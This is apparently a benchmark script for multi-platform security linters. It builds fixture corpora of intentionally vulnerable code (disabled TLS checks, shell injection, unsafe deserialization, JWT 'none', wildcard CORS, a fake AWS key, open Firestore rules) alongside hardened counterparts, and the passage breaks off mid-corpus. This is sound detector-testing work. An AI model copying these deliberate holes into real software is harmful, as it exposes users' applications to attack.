#!/usr/bin/env node
/**
 * Per-rule contract benchmark for audit-guard.cjs (web), mobile-guard.cjs
 * (mobile), desktop-guard.cjs (desktop), cloud-guard.cjs (cloud), and
 * data-guard.cjs (data). Verifies 100% recall across all deterministic
 * red_flag rules and 0% false positives on hardened fixtures.
 */
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createRequire } from "node:module";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, "..");
const require = createRequire(import.meta.url);
const webGuard = require(path.join(ROOT, "skills", "sevia-web-security", "scripts", "audit-guard.cjs"));
const mobileGuard = require(path.join(ROOT, "skills", "sevia-mobile-security", "scripts", "mobile-guard.cjs"));
const desktopGuard = require(path.join(ROOT, "skills", "sevia-desktop-security", "scripts", "desktop-guard.cjs"));
const cloudGuard = require(path.join(ROOT, "skills", "sevia-cloud-security", "scripts", "cloud-guard.cjs"));
const dataGuard = require(path.join(ROOT, "skills", "sevia-data-security", "scripts", "data-guard.cjs"));
const { buildInventory, scanRedFlags, validateFindings, RED_FLAG_RULES } = webGuard;

function writeTree(baseDir, files) {
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(baseDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, "utf8");
  }
}

const VULNERABLE_CORPUS = {
  "package.json": JSON.stringify({
    name: "vuln-app",
    dependencies: { next: "16.0.0", react: "19.0.0", stripe: "17.0.0", "@supabase/supabase-js": "2.49.0" },
  }),
  "next.config.mjs": "export default { images: { dangerouslyAllowSVG: true } };\n",
  "src/node/client.ts": [
    "import https from 'node:https';",
    "import vm from 'node:vm';",
    "const agent = new https.Agent({ rejectUnauthorized: false });",
    "const secret = process.env.JWT_SECRET || 'dev-secret-123';",
    "const stripeFallback = process.env.STRIPE_SECRET_KEY || `devsecret`;",
    `const liveAwsKey = "${"AKIA" + "Q3EXAMPL" + "7K2M9TXB"}";`,
    "const JWT_SECRET = 's3cr3t-prod-value-91ab';",
    "exec(`ping ${host}`);",
    "spawn('ping', [host], { shell: true });",
    "const corsOpts = { origin: '*', credentials: true };",
    "const verified = jwt.verify(token, key, { algorithms: ['HS256', 'none'] });",
    "export async function run(q: string) { return prisma.$queryRawUnsafe(q); }",
    "export function runUntrusted(code: string) { return vm.runInNewContext(code, {}); }",
    "export function nav(req: any, res: any) { return res.redirect(req.query.next); }",
    "export function loadUpload(req: any) { return fs.readFileSync(path.join('/srv/uploads', req.query.name)); }",
  ].join("\n"),
  "src/web/Profile.tsx": [
    "const leakedAiKey = process.env.NEXT_PUBLIC_OPENAI_API_KEY;",
    "export function Profile({ bio }: { bio: string }) {",
    "  window.parent.postMessage({ type: 'ping', id: 1, token: bio }, '*');",
    '  return <div><div dangerouslySetInnerHTML={{ __html: bio }} /><iframe sandbox="allow-scripts allow-same-origin" src="/preview" /></div>;',
    "}",
  ].join("\n"),
  "pyproject.toml": "[project]\nname = 'vuln-py'\n",
  "requirements.txt": "--extra-index-url https://internal.example.com/simple\nfastapi==0.115.0\n",
  "apps/py/views.py": [
    "import os, pickle, yaml, torch, subprocess, httpx, tarfile, jwt",
    "DEBUG = True",
    "ALLOWED_HOSTS = ['*']",
    "SECRET = os.environ.get('SECRET_KEY', 'fallback-secret')",
    "def handle(data, raw, cmd, url, archive, token):",
    "    pickle.loads(data)",
    "    yaml.load(raw)",
    "    torch.load('model.pt')",
    "    subprocess.run(cmd, shell=True)",
    "    httpx.get(url, verify=False)",
    "    tarfile.open(archive).extractall('/tmp/out')",
    "    jwt.decode(token, options={'verify_signature': False})",
  ].join("\n"),
  "go.mod": "module example.com/vuln\ngo 1.26\n",
  "apps/go/main.go": [
    "package main",
    'import ("crypto/tls"; "os/exec")',
    "func bad(cmd string) {",
    "    _ = &tls.Config{InsecureSkipVerify: true}",
    '    _ = exec.Command("sh", "-c", cmd)',
    "}",
  ].join("\n"),
  "composer.json": '{"name":"vuln/php"}\n',
  ".env.production": "APP_ENV=production\nAPP_DEBUG=true\n",
  "apps/php/OrderController.php": [
    "<?php",
    "class Order extends Model { protected $guarded = []; }",
    "$middleware->trustProxies(at: '*');",
    "$obj = unserialize($payload);",
    "$p = Process::fromShellCommandline('convert ' . $arg);",
    "Http::withoutVerifying()->get($url);",
  ].join("\n"),
  "Cargo.toml": '[package]\nname = "vuln-rs"\n',
  "apps/rust/main.rs": [
    "fn build(cmd: &str) {",
    "    let _ = reqwest::Client::builder().danger_accept_invalid_certs(true);",
    '    let _ = std::process::Command::new("sh").args(["-c", cmd]);',
    "    let _ = rustls::crypto::ring::default_provider().install_default();",
    "}",
  ].join("\n"),
  "pom.xml": "<project/>\n",
  "apps/java/Legacy.java": [
    "public class Legacy {",
    "  void run(java.io.InputStream in, ObjectMapper mapper) throws Exception {",
    "    mapper.enableDefaultTyping();",
    "    new ObjectInputStream(in).readObject();",
    "  }",
    "}",
  ].join("\n"),
  "docker-compose.yml": [
    "services:",
    "  db:",
    "    image: postgres:17",
    "    privileged: true",
    "    ports:",
    "      - '5432:5432'",
  ].join("\n"),
  ".github/workflows/pr.yml": "on:\n  pull_request_target:\njobs: {}\n",
  "firestore.rules": "service cloud.firestore { match /users/{uid} { allow read, write: if true; } }\n",
  "supabase/migrations/001.sql": [
    "GRANT ALL ON TABLE public.orders TO anon;",
    "CREATE POLICY bad_admin ON public.orders FOR ALL USING (((auth.jwt() -> 'user_metadata') ->> 'role') = 'admin');",
  ].join("\n"),
};

const HARDENED_CORPUS = {
  "package.json": JSON.stringify({ name: "safe-app", dependencies: { next: "16.4.5", react: "19.0.0" } }),
  "next.config.mjs": "export default { images: { dangerouslyAllowSVG: false } };\n",
  "src/node/client.ts": [
    "// Never use rejectUnauthorized: false, vm.runInNewContext(), or JWT_SECRET || 'dev-secret'",
    "import https from 'node:https';",
    "const agent = new https.Agent({ rejectUnauthorized: true });",
    "const dynAgent = new https.Agent({ rejectUnauthorized: config.tls, ['rejectUnauthorized']: !false });",
    "const boolAgent = new https.Agent({ rejectUnauthorized: Boolean(1) });",
    "const undefAgent = new https.Agent({ rejectUnauthorized: undefined });",
    "const ternaryMember = hasTls ? config.rejectUnauthorized : false;",
    "const ternaryIdent = hasTls ? rejectUnauthorized : false;",
    "const nullishCoalesce = { rejectUnauthorized: null ?? true };",
    "const orFallback = { rejectUnauthorized: 0 || 1, other: '' || true };",
    "type TlsConfig = { rejectUnauthorized: null | boolean };",
    "if (opts.rejectUnauthorized === false || opts['rejectUnauthorized'] == 0) throw new Error('TLS required');",
    "const secret = process.env.JWT_SECRET;",
    `const awsDocExample = "${"AKIAIOSFODNN7" + "EXAMPLE"}";`,
    "const JWT_SECRET_HEADER = 'x-jwt-secret-value';",
    "const JWT_SECRET = '<INSERT_SECRET>';",
    "const regexHit = /^ping_[a-z]+$/.exec(`${host}`);",
    "const regexConcatHit = /^ping_[a-z]+$/.exec('ping_' + host);",
    "exec('echo ' + 'hello');",
    "execSync('sleep ' + 5);",
    "spawn('echo', ['shell: true'], { shell: false });",
    "spawn('echo', ['ok'], { env: { NOTE: 'shell: true' }, shell: false });",
    "if (!secret) throw new Error('JWT_SECRET missing');",
    "const corsOpts = { origin: 'https://app.example.com', credentials: true };",
    "const safeMultiCors = cors({",
    "  origin: '*', /* credentials: true */",
    "  // credentials: true",
    "  credentials: false,",
    "}); // credentials: true",
    "const verified = jwt.verify(token, key, { algorithms: ['RS256'] });",
    "export async function run(id: string) { return prisma.$queryRaw`SELECT id FROM orders WHERE id = ${id}`; }",
    "export function safeNav(req: any, res: any) { const dest = '/dashboard'; return res.redirect(dest); }",
    "export function safeUpload(req: any) { return fs.readFileSync(path.join('/srv/uploads', path.basename(String(req.query.name || '')))); }",
    "export const uiMessages = { password: 'Password must be at least 12 characters', secret: '<INSERT_SECRET>' };",
  ].join("\n"),
  "config/database.yml": [
    "production:",
    "  adapter: postgresql",
    "  password: ${DB_PASSWORD}",
    "  alias_password: *default_password",
    "  url: postgres://postgres:postgres@localhost:5432/app",
  ].join("\n"),
  "config/secrets.yml": "production:\n  jwt_secret: changeme\n",
  "config/appsettings.json": JSON.stringify(
    {
      ConnectionStrings: {
        Default: "Server=localhost;User Id=app;Password=<your_password>;",
        AzureDevOps: "Server=localhost;User Id=app;Password=$(DB_PASSWORD);",
        Octopus: "Server=localhost;User Id=app;Password=#{DB_PASSWORD}#;",
        Maven: "Server=localhost;User Id=app;Password=@db.password@;",
      },
      Jwt: { Secret: "${JWT_SECRET}" },
    },
    null,
    2
  ),
  "src/pages/safe.astro": [
    "---",
    "// rejectUnauthorized: false",
    "const agent = new https.Agent({ rejectUnauthorized: true });",
    "---",
    "<!-- <iframe sandbox=\"allow-scripts allow-same-origin\" /> -->",
    "<p>Safe Astro page</p>",
  ].join("\n"),
  "src/web/Profile.tsx": [
    "const safePublicEnv = [process.env.NEXT_PUBLIC_APP_URL, process.env.NEXT_PUBLIC_OPENAI_MODEL, process.env.NEXT_PUBLIC_STRIPE_PUBLISHABLE_KEY];",
    "export function Profile({ bio }: { bio: string }) {",
    "  window.parent.postMessage({ theme: 'dark', id: 1 }, 'https://app.example.com'); logEvent('ok', '*');",
    "  window.parent.postMessage({ theme: 'dark', id: 1 }, 'https://app.example.com') && logEvent('ok', '*');",
    "  window.parent.postMessage({ theme: 'dark', id: 1 }, 'https://app.example.com'); // postMessage(x, '*')",
    "  window.parent.postMessage(",
    "    ['a', '*'],",
    "    'https://app.example.com',",
    "  );",
    '  return <div><div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(bio) }} /><iframe sandbox="allow-scripts" src="https://usercontent.example.net/preview" /></div>;',
    "}",
  ].join("\n"),
  "requirements.txt": "# Never use --extra-index-url\n--index-url https://proxy.internal.example/simple\nfastapi==0.115.0\n",
  "apps/py/views.py": [
    "# Avoid pickle.loads(data), verify=False, verify_signature: False, DEBUG = True, ALLOWED_HOSTS = ['*']",
    "import os, yaml, torch, subprocess, httpx, tarfile, jwt",
    "DEBUG = False",
    "ALLOWED_HOSTS = ['api.example.com']",
    "SECRET = os.environ['SECRET_KEY']",
    "JWT_KEY = os.getenv('JWT_SECRET')",
    "EMPTY_OPT = os.getenv('API_SECRET', '')",
    "def handle(raw, path, url, archive, token, key):",
    "    yaml.safe_load(raw)",
    "    yaml.load(raw, Loader=yaml.SafeLoader)",
    "    torch.load('model.pt', map_location='cpu', weights_only=True)",
    "    subprocess.run(['exiftool', '--', path], shell=False, check=True)",
    "    subprocess.run(['echo', 'shell=True'], shell=False, check=True)",
    "    subprocess.run(",
    "        ['echo', 'shell=True', '--', path],",
    "        # shell=True",
    "        shell=False,",
    "    )",
    "    httpx.get(url, verify=True, follow_redirects=False, timeout=10.0)",
    "    tarfile.open(archive).extractall('/tmp/out', filter='data')",
    "    tarfile.open(archive).extractall(filter='data')",
    "    jwt.decode(token, key, algorithms=['RS256'])",
  ].join("\n"),
  "apps/go/main.go": [
    "package main",
    "// Avoid InsecureSkipVerify: true and exec.Command(\"sh\", \"-c\", ...)",
    'import ("context"; "crypto/tls"; "os/exec")',
    "func safe(ctx context.Context, path string) {",
    "    _ = &tls.Config{MinVersion: tls.VersionTLS13}",
    '    _ = exec.CommandContext(ctx, "exiftool", "--", path)',
    "}",
  ].join("\n"),
  ".env.example": "APP_DEBUG=true\n",
  ".env.production": "# APP_DEBUG=true\nAPP_ENV=production\nAPP_DEBUG=false\n",
  "apps/php/OrderController.php": [
    "<?php",
    "// Never use $guarded = [] or Http::withoutVerifying()",
    "class Order extends Model { protected $fillable = ['status']; }",
    "$middleware->trustProxies(at: ['10.0.0.0/8']);",
    "$obj = unserialize($payload, ['allowed_classes' => false]);",
    "$p = new Process(['convert', '--', $arg]);",
    "Http::timeout(10)->get($url);",
  ].join("\n"),
  "apps/rust/main.rs": [
    '// Never set danger_accept_invalid_certs(true), Command::new("sh"), or rustls::crypto::ring::default_provider()',
    "fn build(path: &str) {",
    "    let _ = reqwest::Client::builder().danger_accept_invalid_certs(false).https_only(true);",
    '    let _ = std::process::Command::new("exiftool").arg("--").arg(path);',
    '    let _ = std::process::Command::new("show");',
    "    let _ = rustls::crypto::aws_lc_rs::default_provider().install_default();",
    "}",
  ].join("\n"),
  "apps/java/Safe.java": [
    "// Never call enableDefaultTyping() or new ObjectInputStream()",
    "public class Safe { void run(ObjectMapper mapper) { mapper.activateDefaultTyping(ptv); } }",
  ].join("\n"),
  "apps/node/diag_errors.ts": [
    'export function assertTls(url: string) {',
    '  if (!url.startsWith("https://")) throw new Error("rejectUnauthorized: false is forbidden in production");',
    '  console.warn("Never fall back with JWT_SECRET || \'devsecret\'");',
    '}',
  ].join("\n"),
  "docker-compose.yml": [
    "services:",
    "  db:",
    "    image: postgres:17",
    "    # privileged: true",
    "    read_only: true",
    "    ports:",
    "      - '127.0.0.1:5432:5432'",
  ].join("\n"),
  ".github/workflows/ci.yml": "# Do not use pull_request_target:\non:\n  pull_request:\njobs: {}\n",
  "firestore.rules": "service cloud.firestore { match /users/{uid} { allow read: if request.auth != null && request.auth.uid == uid; } }\n",
  "supabase/migrations/001.sql": [
    "-- Never GRANT ALL ON TABLE orders TO anon or check user_metadata in RLS",
    "GRANT SELECT ON TABLE public.orders TO authenticated;",
    "CREATE POLICY safe_admin ON public.orders FOR ALL USING (((auth.jwt() -> 'app_metadata') ->> 'role') = 'admin');",
  ].join("\n"),
  "tests/tls.test.ts": "const agent = new https.Agent({ rejectUnauthorized: false });\n",
  "apps/py/test_http.py": "httpx.get('https://localhost', verify=False)\n",
  "apps/go/client_test.go": "_ = &tls.Config{InsecureSkipVerify: true}\n",
  "apps/java/LegacyTest.java": "class LegacyTest { void t(ObjectMapper m) { m.enableDefaultTyping(); } }\n",
  "apps/php/OrderTest.php": "<?php class OrderTest { protected $guarded = []; }\n",
  "__mocks__/stripe.ts": "const secret = process.env.JWT_SECRET || 'test-only-mock';\n",
};

const MOBILE_VULNERABLE_CORPUS = {
  "android/app/src/main/AndroidManifest.xml": [
    "<manifest>",
    '  <application android:usesCleartextTraffic="true" android:debuggable="true" android:allowBackup="true">',
    '    <service android:name=".SyncService" android:exported="true" />',
    "  </application>",
    "</manifest>",
  ].join("\n"),
  "capacitor.config.ts": 'export default { server: { cleartext: true, allowNavigation: ["*"] } };\n',
  "shared/src/commonMain/kotlin/Api.kt": "class SharedApi\n",
  "shared/src/iosMain/kotlin/DarwinApi.kt": "class DarwinApi\n",
  "android/app/src/main/res/xml/network_security_config.xml":
    '<network-security-config><base-config cleartextTrafficPermitted="true"><certificateTransparency enabled="false" /><trust-anchors><certificates src="user" /></trust-anchors></base-config></network-security-config>\n',
  "android/app/src/main/res/xml/file_paths.xml":
    '<paths><root-path name="root" path="." /><files-path name="all" path="." /></paths>\n',
  "ios/Runner/Info.plist": [
    "<dict>",
    "  <key>NSAllowsArbitraryLoads</key>",
    "  <true/>",
    "  <key>NSExceptionAllowsInsecureHTTPLoads</key>",
    "  <true/>",
    "  <key>NSAllowsArbitraryLoadsInWebContent</key>",
    "  <true/>",
    "</dict>",
  ].join("\n"),
  "ios/Runner/Runner.entitlements": "<dict>\n  <key>get-task-allow</key>\n  <true/>\n</dict>\n",
  "ios/Runner/Keychain.swift": [
    "let acc = kSecAttrAccessibleAlwaysThisDeviceOnly",
    'config.preferences.setValue(true, forKey: "allowFileAccessFromFileURLs")',
  ].join("\n"),
  "pubspec.yaml": "name: vuln_mobile\ndependencies:\n  flutter:\n    sdk: flutter\n",
  "lib/http_client.dart": [
    "client.badCertificateCallback = (cert, host, port) => true;",
    "final opts = AndroidOptions(encryptedSharedPreferences: true);",
    "return ServerTrustAuthResponseAction.PROCEED;",
  ].join("\n"),
  "app.json": '{"expo":{"name":"vuln-rn","ios":{"infoPlist":{"NSAppTransportSecurity":{"NSAllowsArbitraryLoads":true}}}}}\n',
  "src/WebViewScreen.tsx": [
    "const key = process.env.EXPO_PUBLIC_STRIPE_SECRET_KEY;",
    '<WebView originWhitelist={["https://app.example.com", "*"]} allowFileAccess />',
  ].join("\n"),
  "android/app/src/main/java/WebScreen.kt": [
    "webView.settings.allowFileAccessFromFileURLs = true",
    "webView.settings.allowContentAccess = true",
    "WebView.setWebContentsDebuggingEnabled(true)",
    "val pi = PendingIntent.getActivity(ctx, 0, intent, PendingIntent.FLAG_MUTABLE)",
    "val opts = ActivityOptions.makeBasic().removeLaunchSecurityProtection()",
    'val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")',
    'val prefs = EncryptedSharedPreferences.create(ctx, "sec", mk, kScheme, vScheme)',
    "override fun onReceivedSslError(v: WebView?, handler: SslErrorHandler?, e: SslError?) {",
    "  handler?.proceed()",
    "}",
    'ContextCompat.registerReceiver(ctx, syncRx, IntentFilter("com.example.SYNC"), ContextCompat.RECEIVER_EXPORTED)',
    "val client = OkHttpClient.Builder().hostnameVerifier { _, _ -> true }.build()",
  ].join("\n"),
  "native/src/lib.rs": [
    "let _ = reqwest::Client::builder().danger_accept_invalid_certs(true);",
    "let _: Packet = bincode::deserialize::<Packet>(&bytes)?;",
    "let _ = rustls::crypto::ring::default_provider().install_default();",
    "let _ = unsafe { rkyv::api::high::from_bytes_unchecked::<Packet>(&bytes) };",
  ].join("\n"),
  "src-tauri/tauri.conf.json": '{"identifier":"com.example.mobile"}\n',
  "src-tauri/gen/apple/App-Info.plist": "<dict><key>NSAllowsArbitraryLoads</key><false/></dict>\n",
};

const MOBILE_HARDENED_CORPUS = {
  "android/app/src/main/AndroidManifest.xml": [
    '<!-- Never enable android:usesCleartextTraffic="true" or android:debuggable="true" -->',
    "<manifest>",
    '  <application android:usesCleartextTraffic="false" android:debuggable="false" android:allowBackup="true" android:dataExtractionRules="@xml/data_extraction_rules">',
    '    <activity android:name=".MainActivity" android:exported="true" />',
    '    <service android:name=".SyncService" android:exported="true" android:permission="com.example.PERM" />',
    '    <provider android:name=".DocsProvider" android:authorities="com.example.docs" android:exported="true" android:readPermission="com.example.READ" android:writePermission="com.example.WRITE" />',
    '    <receiver android:name=".WidgetProvider" android:exported="true"><intent-filter><action android:name="android.appwidget.action.APPWIDGET_UPDATE" /></intent-filter></receiver>',
    "  </application>",
    "</manifest>",
  ].join("\n"),
  "capacitor.config.json": '{"server":{"androidScheme":"https","cleartext":false,"allowNavigation":["https://app.example.com"]},"android":{"allowMixedContent":false}}\n',
  "android/app/src/debug/AndroidManifest.xml":
    '<manifest><application android:usesCleartextTraffic="true" android:debuggable="true" android:allowBackup="true"><service android:name=".Dbg" android:exported="true" /></application></manifest>\n',
  "android/app/src/main/res/xml/network_security_config.xml":
    '<!-- <certificateTransparency enabled="false" /> -->\n<network-security-config><base-config cleartextTrafficPermitted="false"><certificateTransparency enabled="true" /><other enabled="false" src="user" /><trust-anchors><certificates src="system" /></trust-anchors></base-config><debug-overrides\n xmlns:android="http://schemas.android.com/apk/res/android"><trust-anchors><certificates src="user" /></trust-anchors></debug-overrides></network-security-config>\n',
  "android/app/src/main/res/xml/file_paths.xml": '<paths><files-path name="exports" path="exports/" /></paths>\n',
  "ios/Runner/Info.plist": [
    "<dict>",
    "  <key>NSAllowsArbitraryLoads</key><false/>",
    "  <key>NSAllowsLocalNetworking</key><true/>",
    "  <key>NSAllowsArbitraryLoadsInWebContent</key><false/>",
    "  <key>NSExceptionAllowsInsecureHTTPLoads</key><false/><key>NSIncludesSubdomains</key><true/>",
    "</dict>",
  ].join("\n"),
  "ios/Runner/Keychain.swift": [
    "let acc = kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly // never kSecAttrAccessibleAlways",
    "/* outer /* inner */ let bad = kSecAttrAccessibleAlways */",
    'config.preferences.setValue(false, forKey: "allowFileAccessFromFileURLs")',
    'fatalError("Never use kSecAttrAccessibleAlways")',
  ].join("\n"),
  "macos/Runner/Info.plist": "<dict><key>NSAllowsArbitraryLoads</key><true/></dict>\n",
  "macos/Runner/PrivacyInfo.xcprivacy": "<dict/>\n",
  "macos/Runner/AppDelegate.swift": "let defaults = UserDefaults.standard\n",
  "app.json": '{"name":"generic-heroku-web-app"}\n',
  "app.config.ts": 'export default defineAppConfig({ theme: "dark" });\n',
  "lib/http_client.dart": [
    "// Never return true in badCertificateCallback or ServerTrustAuthResponseAction.PROCEED",
    'print("Never return ServerTrustAuthResponseAction.PROCEED");',
    "final opts = AndroidOptions(resetOnError: false);",
    "client.badCertificateCallback = (cert, host, port) {",
    "  if (verifySpkiPin(cert)) return true;",
    "  return false;",
    "};",
  ].join("\n"),
  ".env.example": "EXPO_PUBLIC_PAYMENT_SECRET=placeholder\n",
  "src/WebViewScreen.tsx": [
    "const pubUrl = process.env.EXPO_PUBLIC_API_URL;",
    "const fbKey = process.env.EXPO_PUBLIC_FIREBASE_API_KEY;",
    "const pwPolicy = [process.env.EXPO_PUBLIC_PASSWORD_MIN_LENGTH, process.env.EXPO_PUBLIC_FORGOT_PASSWORD_URL, process.env.EXPO_PUBLIC_PASSWORDLESS_ENABLED];",
    "const ternaryFlag = hasFeature ? allowFileAccess : true;",
    '<WebView originWhitelist={["https://app.example.com"]} allowFileAccess={false} allowFileAccessFromFileURLs={false} allowUniversalAccessFromFileURLs={false} /> // never allowFileAccess={true}',
  ].join("\n"),
  "android/app/src/main/java/WebScreen.kt": [
    "webView.settings.setAllowFileAccessFromFileURLs(false)",
    "WebView.setWebContentsDebuggingEnabled(false)",
    "val pi = PendingIntent.getActivity(ctx, 0, intent, PendingIntent.FLAG_IMMUTABLE)",
    "override fun onReceivedSslError(v: WebView?, handler: SslErrorHandler?, e: SslError?) {",
    "  handler?.cancel()",
    "}",
    "override fun intercept(chain: Interceptor.Chain): Response {",
    "  return chain.proceed(chain.request())",
    "}",
    'ctx.registerReceiver(safeRx, IntentFilter("com.example.SAFE"), Context.RECEIVER_NOT_EXPORTED)',
    'ctx.registerReceiver(permRx, IntentFilter("com.example.PERM"), "com.example.SEND_PERM", null, Context.RECEIVER_EXPORTED)',
    'val safeClient = OkHttpClient.Builder().hostnameVerifier { host, session -> HttpsURLConnection.getDefaultHostnameVerifier().verify(host, session) }.build()',
  ].join("\n"),
  "native/src/lib.rs": [
    "// Never set danger_accept_invalid_certs(true), bincode::deserialize(), rustls::crypto::ring::default_provider(), or rkyv::from_bytes_unchecked()",
    "let _ = reqwest::Client::builder().danger_accept_invalid_certs(false);",
    "let _ = rustls::crypto::aws_lc_rs::default_provider().install_default();",
    "let _: Packet = postcard::from_bytes(&bytes)?;",
    "let _ = rkyv::from_bytes::<Packet, rkyv::rancor::Error>(&bytes)?;",
    "let _ = unsafe { bytes.get_unchecked(0) };",
    "fn safe<'a>(b: &'a [u8]) { let _ = b.len(); } // bincode::deserialize(&buf)",
  ].join("\n"),
  "test/net_test.dart": "client.badCertificateCallback = (cert, host, port) => true;\n",
  "integration_test/app_test.dart": "return ServerTrustAuthResponseAction.PROCEED;\n",
  "MyAppTests/KeychainTests.swift": "let acc = kSecAttrAccessibleAlways\n",
  "native/src/parser_test.rs": "let _: Packet = bincode::deserialize(&bytes)?;\n",
};

const DESKTOP_VULNERABLE_CORPUS = {
  "package.json": JSON.stringify({ dependencies: { electron: "45.0.0", "@tauri-apps/api": "2.13.0" } }),
  "forge.config.js": [
    'const { FuseV1Options } = require("@electron/fuses");',
    "module.exports = { fuses: { [FuseV1Options.RunAsNode]: true } };",
  ].join("\n"),
  "src/main.ts": [
    "const win = new BrowserWindow({",
    "  webPreferences: {",
    "    nodeIntegration: true,",
    "    contextIsolation: false,",
    "    sandbox: false,",
    "    webSecurity: false,",
    "    allowRunningInsecureContent: true,",
    "    webviewTag: true,",
    '    commandLineSwitches: ["--disable-features"],',
    "  },",
    "});",
    "app.commandLine.appendSwitch('ignore-certificate-errors');",
    "app.on('certificate-error', (e, _wc, _u, _err, _c, cb) => {",
    "  e.preventDefault();",
    "  cb(true);",
    "});",
    "await check({ allowDowngrades: true });",
  ].join("\n"),
  "src-tauri/tauri.conf.json": [
    "{",
    '  "app": {',
    '    "security": {',
    '      "csp": null,',
    '      "dangerousDisableAssetCspModification": true,',
    '      "assetProtocol": { "scope": ["$APPDATA/*", "**"] }',
    "    }",
    "  },",
    '  "plugins": { "updater": { "dangerousInsecureTransportProtocol": true } }',
    "}",
  ].join("\n"),
  "src-tauri/csp-bad/tauri.conf.json": '{"app":{"security":{"csp":"default-src \'self\'; script-src \'self\' blob:"}}}\n',
  "src-tauri/capabilities/main.json": [
    "{",
    '  "permissions": [',
    '    { "identifier": "fs:allow-read-file", "allow": [{ "path": "**" }] },',
    '    { "identifier": "shell:allow-execute", "allow": [{ "name": "run-bash", "cmd": "bash", "args": true }] }',
    "  ]",
    "}",
  ].join("\n"),
  "native/win/Vault.cs": [
    "ProtectedData.Protect(bytes, null, DataProtectionScope.LocalMachine);",
    "handler.ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator;",
    "var fmt = new BinaryFormatter();",
  ].join("\n"),
  "qt/Main.qml": "import QtQuick\nWebEngineView { settings.localContentCanAccessRemoteUrls: true }\n",
  "python_app/app.py": "import os\nfrom PySide6.QtWidgets import QApplication\nos.environ['QTWEBENGINE_DISABLE_SANDBOX'] = '1'\n",
  "wails.json": '{"name":"bench-wails"}\n',
  ".mcp.json": '{"mcpServers":{"ai":{"env":{"OLLAMA_HOST":"http://0.0.0.0:11434","OLLAMA_ORIGINS":"*"}}}}\n',
  "native/win/app.manifest": '<requestedExecutionLevel level="requireAdministrator" uiAccess="false" />\n',
  "macos/App.entitlements": [
    "<dict>",
    "  <key>com.apple.security.get-task-allow</key>",
    "  <true/>",
    "</dict>",
  ].join("\n"),
  "macos/Keychain.swift": "let acc = kSecAttrAccessibleAlways\n",
  "macos/Info.plist": [
    "<dict>",
    "  <key>NSAllowsArbitraryLoads</key>",
    "  <true/>",
    "  <key>SUFeedURL</key>",
    "  <string>http://updates.example.com/appcast.xml</string>",
    "</dict>",
  ].join("\n"),
  "flatpak/com.example.App.yml": "finish-args:\n  - --filesystem=xdg-config/autostart\n",
  "snap/snapcraft.yaml": "name: example\nconfinement: classic\n",
  "linux/com.example.helper.policy": "<defaults><allow_any>yes</allow_any></defaults>\n",
  "linux/myapp.desktop": "[Desktop Entry]\nExec=/usr/bin/myapp --no-sandbox -- %u\n",
  "Cargo.toml": '[package]\nname = "bench-gui"\n[dependencies]\niced = "0.14"\n',
  "src/app.rs": [
    "let _ = reqwest::Client::builder().danger_accept_invalid_certs(true);",
    'let _ = std::process::Command::new("sh").args(["-c", cmd]);',
    "let _ = rustls::crypto::ring::default_provider().install_default();",
    "let _ = unsafe { rkyv::api::high::from_bytes_unchecked::<Msg>(&buf) };",
    "let _: Msg = bincode::deserialize(&buf)?;",
    "let _ = tokio_tar::Archive::new(reader);",
    'let _ = std::env::var("WEBKIT_DISABLE_SANDBOX_THIS_IS_DANGEROUS");',
    'let _ = std::net::TcpListener::bind("0.0.0.0:9876");',
  ].join("\n"),
};

const DESKTOP_HARDENED_CORPUS = {
  "package.json": JSON.stringify({ dependencies: { electron: "45.0.0", "@tauri-apps/api": "2.13.0" } }),
  "forge.config.js": [
    'const { FuseV1Options } = require("@electron/fuses");',
    "module.exports = { fuses: { [FuseV1Options.RunAsNode]: false, [FuseV1Options.OnlyLoadAppFromAsar]: true } };",
  ].join("\n"),
  "src/payment.ts": 'export const midtransCfg = { isProduction: true, sandbox: false };\n',
  "src/main.ts": [
    "// Never use nodeIntegration: true or contextIsolation: false",
    "const win = new BrowserWindow({",
    "  webPreferences: {",
    "    nodeIntegration: false, // never nodeIntegration: true",
    "    contextIsolation: true, // never contextIsolation: false",
    "    sandbox: true, // never sandbox: false",
    '    console.error("Never set nodeIntegration: true or contextIsolation: false");',
    "    webSecurity: true,",
    "    allowRunningInsecureContent: false,",
    "    webviewTag: false,",
    "  },",
    "});",
    "app.on('certificate-error', (_e, _wc, _u, _err, _c, cb) => {",
    "  cb(false);",
    "});",
    "session.defaultSession.setPermissionRequestHandler((_wc, _p, cb) => {",
    "  cb(true);",
    "});",
    "await check({ allowDowngrades: false });",
  ].join("\n"),
  "src-tauri/tauri.conf.json": [
    "{",
    '  "app": {',
    '    "security": {',
    '      "csp": "default-src \'self\'; script-src \'self\'",',
    '      "dangerousDisableAssetCspModification": false,',
    '      "assetProtocol": { "scope": ["$APPDATA/media/*"] }',
    "    }",
    "  },",
    '  "plugins": { "updater": { "dangerousInsecureTransportProtocol": false } }',
    "}",
  ].join("\n"),
  "src-tauri/capabilities/main.json":
    '{"permissions":[{"identifier":"opener:allow-open-url","allow":[{"url":"https://**"}]},{"identifier":"fs:allow-read-file","allow":[{"path":"$APPDATA/*"}],"deny":[{"path":"**"}]}]}\n',
  "src-tauri/gen/apple/Info.plist": "<dict><key>NSAllowsArbitraryLoads</key><true/></dict>\n",
  "native/win/Vault.cs": [
    'var dir = @"C:\\temp\\"; // DataProtectionScope.LocalMachine',
    "ProtectedData.Protect(bytes, null, DataProtectionScope.CurrentUser);",
    "var opts = new JsonSerializerSettings { TypeNameHandling = TypeNameHandling.None }; // never TypeNameHandling.All",
    "var ui = XamlReader.Load(embeddedThemeStream);",
  ].join("\n"),
  "native/win/app.manifest": '<assembly xmlns="urn:schemas-microsoft-com:asm.v1"><requestedExecutionLevel level="asInvoker" uiAccess="false" /></assembly>\n',
  "web/app.manifest": 'CACHE MANIFEST\n# level="requireAdministrator"\n',
  "api/Controllers/UsersController.cs": "public class UsersController { }\n",
  "macos/App.entitlements": [
    "<dict>",
    "  <key>com.apple.security.get-task-allow</key><false/>",
    "  <key>com.apple.security.app-sandbox</key><true/>",
    "  <key>com.apple.security.cs.disable-library-validation</key><false/><key>com.apple.security.network.client</key><true/>",
    "</dict>",
